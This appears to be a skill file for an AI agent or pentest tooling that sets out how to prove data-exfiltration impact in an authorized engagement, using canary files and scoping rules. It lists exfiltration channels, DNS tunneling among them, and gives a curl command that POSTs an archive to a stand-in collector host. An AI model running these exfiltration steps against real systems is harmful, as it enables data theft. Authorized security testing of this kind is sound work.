---
name: data-exfiltration
description: Use when proving data access and exfiltration impact within an authorized engagement, using the minimum data necessary.
---

# Data Exfiltration (4th Platoon — BlackOps Unit)

## Prove access, not theft
- List directory metadata or read one record.
- Use a canary file for transfer tests.
- Hash the proof artifact; do not keep real user data.

## Channels
- HTTPS POST to an authorized collector.
- DNS tunneling (low bandwidth) if RoE allows.
- SMB/SSH/SCP to an authorized host.
- Cloud storage with a scoped, temporary credential.

## Commands
```bash
tar -czf /tmp/canary.tgz /path/canary.txt
curl -s -X POST --data-binary @/tmp/canary.tgz https://collector/upload
```

## Rules
- Explicit authorization required for any real data movement.
- Encrypt in transit and at rest.
- Log volume, timestamps, and destination.
- Delete transferred data after proof unless retention is required.
- Never exfiltrate PII/PHI/financial data without written scope.
